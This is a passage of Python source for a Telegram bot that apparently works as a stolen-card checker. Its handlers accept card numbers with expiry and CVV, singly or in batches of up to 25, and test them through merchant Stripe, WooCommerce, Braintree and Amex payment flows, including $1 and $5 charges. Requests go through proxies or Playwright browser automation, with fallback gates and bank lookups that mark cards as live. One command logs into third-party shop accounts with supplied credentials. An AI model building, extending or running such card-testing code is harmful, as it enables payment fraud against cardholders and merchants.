async def mass_charge4_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Charge Gate 4"""
    await mass_with_gateway(update, context, gateway_fn=charge4_check, gateway_name='Charge Gate 4')


async def mass_charge5_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Charge Gate 5"""
    await mass_with_gateway(update, context, gateway_fn=charge5_check, gateway_name='Charge Gate 5')


async def woostripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """WooStripe - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/woostripe ', '/ws ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, woostripe_check, "WooStripe", "woostripe")


async def mass_woostripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=woostripe_check, gateway_name='WooStripe')


async def woostripe_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """WooStripe Authentication (3D Secure)"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking with WooStripe (Auth)...\n{get_proxy_status_emoji()}")
    result, proxy_ok = await call_gateway_with_timeout(woostripe_auth_check, card_num, card_mon, card_yer, card_cvc, timeout=22, proxy=PROXY, gateway_name='woostripe_auth')
    
    # Map response to standardized status
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["approved", "authenticated", "verified", "3d secure"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="WooStripe (Auth)",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=0.5,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    response_text = formatted_response
    
    await processing.edit_text(response_text, parse_mode='HTML')


async def mass_woostripe_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=woostripe_auth_check, gateway_name='WooStripe (Auth)')


async def woostripe_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """WooStripe Charge"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking with WooStripe (Charge)...\n{get_proxy_status_emoji()}")
    result, proxy_ok = await call_gateway_with_timeout(woostripe_charge_check, card_num, card_mon, card_yer, card_cvc, timeout=22, proxy=PROXY, gateway_name='woostripe_charge')
    
    # Map response to standardized status
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="WooStripe (Charge)",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=0.5,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    response_text = formatted_response
    
    await processing.edit_text(response_text, parse_mode='HTML')


async def mass_woostripe_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=woostripe_charge_check, gateway_name='WooStripe (Charge)')


async def wsc_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """WooStripe Browser Auth ($0) - Uses browser automation via Playwright"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking card...\n{get_proxy_status_emoji()}")
    
    # Time the gateway call
    start_time = time.time()
    try:
        result, success = await asyncio.wait_for(
            woostripe_browser_auth_async(card_num, card_mon, card_yer, card_cvc),
            timeout=25
        )
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = True
    except asyncio.TimeoutError:
        result = "TIMEOUT ⏱️ Browser check exceeded 25s timeout"
        success = False
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = False
    except Exception as e:
        result = f"ERROR ❌ {str(e)[:50]}"
        success = False
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = False
    
    # Map response to standardized status - check message content first
    if result and "APPROVED" in result.upper():
        status = ApprovalStatus.APPROVED
    elif result and "CVV" in result.upper():
        status = ApprovalStatus.CVV_ISSUE
    elif result and "INSUFFICIENT" in result.upper():
        status = ApprovalStatus.INSUFFICIENT_FUNDS
    elif result and "DECLINED" in result.upper():
        status = ApprovalStatus.DECLINED
    else:
        status = ApprovalStatus.DECLINED
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Get gateway amount
    gateway_amount = get_gateway_amount('woostripe_auth')
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="WooStripe Browser Auth",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country,
        amount_usd=gateway_amount
    )
    response_text = formatted_response
    
    # Record metrics
    record_metric('wsc_auth', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    await processing.edit_text(response_text, parse_mode='HTML')


async def wsc1_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """WooStripe Browser $1 Charge - Uses browser automation via Playwright"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking card...\n{get_proxy_status_emoji()}")
    
    # Time the gateway call
    start_time = time.time()
    try:
        result, success = await asyncio.wait_for(
            woostripe_browser_charge_1_async(card_num, card_mon, card_yer, card_cvc),
            timeout=25
        )
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = True
    except asyncio.TimeoutError:
        result = "TIMEOUT ⏱️ Browser check exceeded 25s timeout"
        success = False
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = False
    except Exception as e:
        result = f"ERROR ❌ {str(e)[:50]}"
        success = False
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = False
    
    # Map response to standardized status - check message content first
    if result and "APPROVED" in result.upper():
        status = ApprovalStatus.APPROVED
    elif result and "CVV" in result.upper():
        status = ApprovalStatus.CVV_ISSUE
    elif result and "INSUFFICIENT" in result.upper():
        status = ApprovalStatus.INSUFFICIENT_FUNDS
    elif result and "DECLINED" in result.upper():
        status = ApprovalStatus.DECLINED
    else:
        status = ApprovalStatus.DECLINED
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Get gateway amount
    gateway_amount = get_gateway_amount('woostripe')
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="WooStripe Browser $1 Charge",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country,
        amount_usd=gateway_amount
    )
    response_text = formatted_response
    
    # Record metrics
    record_metric('wsc1', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    await processing.edit_text(response_text, parse_mode='HTML')


async def wsc5_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """WooStripe Browser $5 Charge - Uses browser automation via Playwright"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking card...\n{get_proxy_status_emoji()}")
    
    # Time the gateway call
    start_time = time.time()
    try:
        result, success = await asyncio.wait_for(
            woostripe_browser_charge_5_async(card_num, card_mon, card_yer, card_cvc),
            timeout=25
        )
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = True
    except asyncio.TimeoutError:
        result = "TIMEOUT ⏱️ Browser check exceeded 25s timeout"
        success = False
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = False
    except Exception as e:
        result = f"ERROR ❌ {str(e)[:50]}"
        success = False
        elapsed_sec = round(time.time() - start_time, 2)
        proxy_ok = False
    
    # Map response to standardized status - check message content first
    if result and "APPROVED" in result.upper():
        status = ApprovalStatus.APPROVED
    elif result and "CVV" in result.upper():
        status = ApprovalStatus.CVV_ISSUE
    elif result and "INSUFFICIENT" in result.upper():
        status = ApprovalStatus.INSUFFICIENT_FUNDS
    elif result and "DECLINED" in result.upper():
        status = ApprovalStatus.DECLINED
    else:
        status = ApprovalStatus.DECLINED
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Get gateway amount
    gateway_amount = get_gateway_amount('woostripe')
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="WooStripe Browser $5 Charge",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country,
        amount_usd=gateway_amount
    )
    response_text = formatted_response
    
    # Record metrics
    record_metric('wsc5', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    await processing.edit_text(response_text, parse_mode='HTML')


def woostripe_browser_auth_sync(card_num, card_mon, card_yer, card_cvc, proxy=None):
    """Sync wrapper for browser-based WooStripe auth"""
    import asyncio
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(woostripe_browser_auth_async(card_num, card_mon, card_yer, card_cvc))
        return result
    finally:
        loop.close()


def woostripe_browser_charge1_sync(card_num, card_mon, card_yer, card_cvc, proxy=None):
    """Sync wrapper for browser-based WooStripe $1 charge"""
    import asyncio
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(woostripe_browser_charge_1_async(card_num, card_mon, card_yer, card_cvc))
        return result
    finally:
        loop.close()


def woostripe_browser_charge5_sync(card_num, card_mon, card_yer, card_cvc, proxy=None):
    """Sync wrapper for browser-based WooStripe $5 charge"""
    import asyncio
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(woostripe_browser_charge_5_async(card_num, card_mon, card_yer, card_cvc))
        return result
    finally:
        loop.close()


async def mass_wsc_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass WooStripe Browser Auth"""
    await mass_with_gateway(update, context, gateway_fn=woostripe_browser_auth_sync, gateway_name='WooStripe Auth')


async def mass_wsc1_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass WooStripe Browser $1 Charge"""
    await mass_with_gateway(update, context, gateway_fn=woostripe_browser_charge1_sync, gateway_name='WooStripe $1')


async def mass_wsc5_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass WooStripe Browser $5 Charge"""
    await mass_with_gateway(update, context, gateway_fn=woostripe_browser_charge5_sync, gateway_name='WooStripe $5')


# NOTE: districtpeople gate disabled - merchant restriction (integration surface unsupported)
# Original handler moved to _districtpeople_command_original - now returns maintenance message


async def mass_wsc5_maintenance(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Placeholder - original mass_districtpeople redirected to maintenance"""
    pass


async def bgddesigns_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed. Use /sa or /sc for Stripe auth/charge.", parse_mode='HTML')


async def mass_bgddesigns_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed.", parse_mode='HTML')


# NOTE: blemart gate disabled - merchant restriction (integration surface unsupported)
# Original handler replaced with maintenance message handler


async def saintvinson_givewp_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed. Use /sa or /sc for Stripe auth/charge.", parse_mode='HTML')


async def mass_saintvinson_givewp_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed.", parse_mode='HTML')


async def staleks_florida_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed. Use /sa or /sc for Stripe auth/charge.", parse_mode='HTML')


async def mass_staleks_florida_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed.", parse_mode='HTML')


async def ccfoundation_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed. Use /sa or /sc for Stripe auth/charge.", parse_mode='HTML')


async def mass_ccfoundation_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - merchant gateway no longer available"""
    await update.message.reply_text("This merchant gateway has been removed.", parse_mode='HTML')


async def madystripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking with MadyStripe...\n{get_proxy_status_emoji()}")
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(madystripe_check, card_num, card_mon, card_yer, card_cvc, timeout=22, proxy=PROXY, gateway_name='madystripe')
    elapsed_sec = round(time.time() - start_time, 2)
    
    # Map response to standardized status
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Record metrics
    record_metric('MadyStripe', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="MadyStripe",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def mass_madystripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=madystripe_check, gateway_name='MadyStripe')


async def autostripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """AutoStripe - WooCommerce login + Setup Intent flow
    Usage: /autostripe domain|user|pass CARD|MM|YY|CVV
    """
    if not context.args or len(context.args) < 2:
        await update.message.reply_text(
            "<b>AutoStripe - WooCommerce Login Gate</b>\n\n"
            "<b>Usage:</b> <code>/autostripe domain|user|pass CARD|MM|YY|CVV</code>\n\n"
            "<b>Example:</b>\n<code>/autostripe example.com|john@email.com|mypass123 4242424242424242|01|25|123</code>\n\n"
            "<b>How it works:</b>\n"
            "1. Logs into WooCommerce site\n"
            "2. Extracts Stripe public key\n"
            "3. Validates card via Setup Intent (Add Payment Method)\n\n"
            "<i>This is an auth gate ($0 charge)</i>",
            parse_mode='HTML'
        )
        return
    
    site_info = context.args[0]
    card_input = context.args[1]
    
    site_parts = site_info.split('|')
    if len(site_parts) != 3:
        await update.message.reply_text("❌ Invalid site format! Use domain|username|password", parse_mode='HTML')
        return
    
    domain = site_parts[0].strip()
    username = site_parts[1].strip()
    password = site_parts[2].strip()
    
    card_parts = card_input.split('|')
    if len(card_parts) != 4:
        await update.message.reply_text("❌ Invalid card format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = card_parts[0].strip()
    card_mon = card_parts[1].strip()
    card_yer = card_parts[2].strip()[-2:]
    card_cvc = card_parts[3].strip()
    
    processing = await update.message.reply_text(
        f"⏳ AutoStripe checking...\n"
        f"🌐 Domain: {domain}\n"
        f"👤 User: {username[:3]}***\n"
        f"{get_proxy_status_emoji()}",
        parse_mode='HTML'
    )
    
    start_time = time.time()
    
    try:
        result, proxy_ok = await asyncio.to_thread(
            autostripe_check, card_num, card_mon, card_yer, card_cvc,
            domain, username, password, PROXY
        )
    except asyncio.TimeoutError:
        result = "TIMEOUT: Request timed out"
        proxy_ok = True
    except Exception as e:
        result = f"ERROR: {str(e)[:100]}"
        proxy_ok = True
    
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result:
        result_lower = result.lower()
        if any(keyword in result_lower for keyword in ["charged", "approved", "3ds", "card valid", "added successfully"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result_lower or "cvc" in result_lower:
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result_lower:
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    
    record_metric('AutoStripe', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    formatted_response = await format_and_cache_response(
        gateway_name=f"AutoStripe ({domain})",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result) if result else "Unknown",
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def checkout_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /checkout command
    Usage: /checkout CARD|MM|YY|CVV [invoice_url]
    """
    if not context.args:
        await update.message.reply_text(
            "❌ Please provide card and optional invoice URL\n"
            "Format: /checkout CARD|MM|YY|CVV [invoice_url]",
            parse_mode='HTML'
        )
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    # Check for optional invoice URL
    invoice_url = None
    if len(context.args) > 1:
        invoice_url = context.args[1].strip()
    
    processing = await update.message.reply_text(
        f"⏳ Checking with Checkout gateway...\n"
        f"{'🔗 Invoice URL provided' if invoice_url else '⚠️ No invoice URL (may fail)'}\n"
        f"{get_proxy_status_emoji()}",
        parse_mode='HTML'
    )
    
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(checkout_check, card_num, card_mon, card_yer, card_cvc, timeout=22, invoice_url=invoice_url, proxy=PROXY, gateway_name='checkout')
    elapsed_sec = round(time.time() - start_time, 2)
    
    # Map response to standardized status
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Record metrics
    record_metric('Checkout', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="Checkout",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def mass_checkout_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=checkout_check, gateway_name='Checkout')


async def braintree_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Braintree - supports single card or batch of up to 25 cards"""
    raw_text = update.message.text
    for prefix in ['/mbt ', '/braintree ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, braintree_check, "Braintree", "braintree_auth")


async def mass_braintree_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=braintree_check, gateway_name='Braintree')


async def stripe_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stripe Auth - supports single card or batch of up to 25 cards"""
    # Get raw text after command (supports multi-line input)
    raw_text = update.message.text
    # Remove command prefix
    for prefix in ['/sa ', '/stripe_auth ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        # Handle newline after command
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, stripe_auth_check, "Stripe Auth", "stripe_auth")


async def mass_stripe_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=stripe_auth_check, gateway_name='Stripe Auth')


async def amex_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Amex Auth - validates American Express cards (15 digits, 4-digit CVV)"""
    raw_text = update.message.text
    for prefix in ['/amex ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>Amex Auth</b> - Validates American Express cards\n\n"
            "<b>Requirements:</b>\n"
            "• 15-digit card number (starts with 34 or 37)\n"
            "• 4-digit CVV/CID\n\n"
            "<b>Usage:</b>\n"
            "<code>/amex 371449635398431|05|26|1234</code>\n\n"
            "<b>Batch:</b> Up to 25 cards on separate lines",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, amex_auth_check, "Amex Auth", "amex_auth")


async def process_cards_with_gateway(update: Update, raw_text: str, gateway_fn, gateway_name: str, gateway_key: str = None):
    """
    Universal card processor - handles single cards or batch of up to 25.
    Auto-detects format and processes accordingly.
    
    For single card: Shows full response
    For batch (2-25 cards): Shows progress, only posts live cards
    """
    MAX_BULK_CARDS = 25
    
    if not raw_text:
        await update.message.reply_text(
            f"❌ Please provide card(s) in format: CARD|MM|YY|CVV\n\n"
            f"<b>Single:</b> <code>/{gateway_name.lower().replace(' ', '_')} 4111111111111111|05|26|123</code>\n"
            f"<b>Batch (up to 25):</b> Paste multiple cards on new lines",
            parse_mode='HTML'
        )
        return
    
    # Normalize cards from input
    cards = normalize_card_input(raw_text)
    
    if not cards:
        await update.message.reply_text("❌ No valid cards found. Use format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    if len(cards) > MAX_BULK_CARDS:
        await update.message.reply_text(f"❌ Maximum {MAX_BULK_CARDS} cards allowed. Found {len(cards)}.", parse_mode='HTML')
        return
    
    # Get gateway amount
    gateway_amount = get_gateway_amount(gateway_key) if gateway_key else 0.00
    
    # SINGLE CARD - show full response with fallback support
    if len(cards) == 1:
        card_input = cards[0]
        parts = card_input.split('|')
        card_num, card_mon, card_yer, card_cvc = parts[0], parts[1], parts[2], parts[3]
        
        processing = await update.message.reply_text(f"⏳ Checking with {gateway_name} gateway...\n{get_proxy_status_emoji()}")
        
        result, proxy_ok, used_gate = await try_with_fallback(
            gateway_key, gateway_fn, card_num, card_mon, card_yer, card_cvc,
            fallback_map=AUTH_FALLBACKS
        )
        
        if used_gate != gateway_key:
            result = f"{result}\n(Fallback: {used_gate})"
        
        status = ApprovalStatus.DECLINED
        if result and "Error" not in result:
            if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid", "ccn", "live"]):
                status = ApprovalStatus.APPROVED
            elif "cvv" in result.lower():
                status = ApprovalStatus.CVV_ISSUE
            elif "insufficient" in result.lower():
                status = ApprovalStatus.INSUFFICIENT_FUNDS
        
        bank_name, country = lookup_bin_info(card_num)
        
        display_gateway = gateway_name if used_gate == gateway_key else f"{gateway_name} → {used_gate}"
        
        formatted_response = await format_and_cache_response(
            gateway_name=display_gateway,
            card_input=card_input,
            status=status,
            message=result,
            elapsed_sec=0.5,
            security_type=detect_security_type(result),
            vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
            proxy_alive=proxy_ok,
            bank_name=bank_name,
            country=country,
            amount_usd=gateway_amount
        )
        
        await processing.edit_text(formatted_response, parse_mode='HTML')
        return
    
    # BATCH MODE (2-25 cards) - runs in background task so bot stays responsive
    async def run_batch_check():
        """Background task for batch checking - allows bot to handle other commands"""
        for idx, card_input in enumerate(cards, 1):
            parts = card_input.split('|')
            card_num, card_mon, card_yer, card_cvc = parts[0], parts[1], parts[2], parts[3]
            
            # Show processing message for each card
            try:
                processing = await update.message.reply_text(f"⏳ [{idx}/{len(cards)}] Checking with {gateway_name}...\n{get_proxy_status_emoji()}")
            except Exception:
                continue
            
            start_time = time.time()
            result, proxy_ok = await call_gateway_with_timeout(
                gateway_fn, card_num, card_mon, card_yer, card_cvc, 
                timeout=22, proxy=PROXY, gateway_name=gateway_name
            )
            elapsed_sec = round(time.time() - start_time, 2)
            
            status = ApprovalStatus.DECLINED
            if result and "Error" not in result:
                if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid", "ccn", "live"]):
                    status = ApprovalStatus.APPROVED
                elif "cvv" in result.lower():
                    status = ApprovalStatus.CVV_ISSUE
                elif "insufficient" in result.lower():
                    status = ApprovalStatus.INSUFFICIENT_FUNDS
            
            bank_name, country = lookup_bin_info(card_num)
            
            formatted_response = await format_and_cache_response(
                gateway_name=gateway_name,
                card_input=card_input,
                status=status,
                message=result,
                elapsed_sec=elapsed_sec,
                security_type=detect_security_type(result),
                vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
                proxy_alive=proxy_ok,
                bank_name=bank_name,
                country=country,
                amount_usd=gateway_amount
            )
            
            try:
                await processing.edit_text(formatted_response, parse_mode='HTML')
            except Exception:
                pass
            
            # Small delay between cards
            if idx < len(cards):
                await asyncio.sleep(1)
    
    # Spawn background task and return immediately so bot can handle other commands
    asyncio.create_task(run_batch_check())


async def bulk_check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Bulk card check - paste up to 25 cards in message (no file needed).
    Usage: /bulk followed by cards on new lines, or /bulk CARD1 CARD2 ...
    
    Supports multiple formats:
    - 4111111111111111|05|26|123
    - 4111 1111 1111 1111 05/26 123
    - 4111-1111-1111-1111,05,26,123
    """
    MAX_BULK_CARDS = 25
    
    # Get raw text from message (everything after command)
    raw_text = update.message.text
    # Remove command prefix
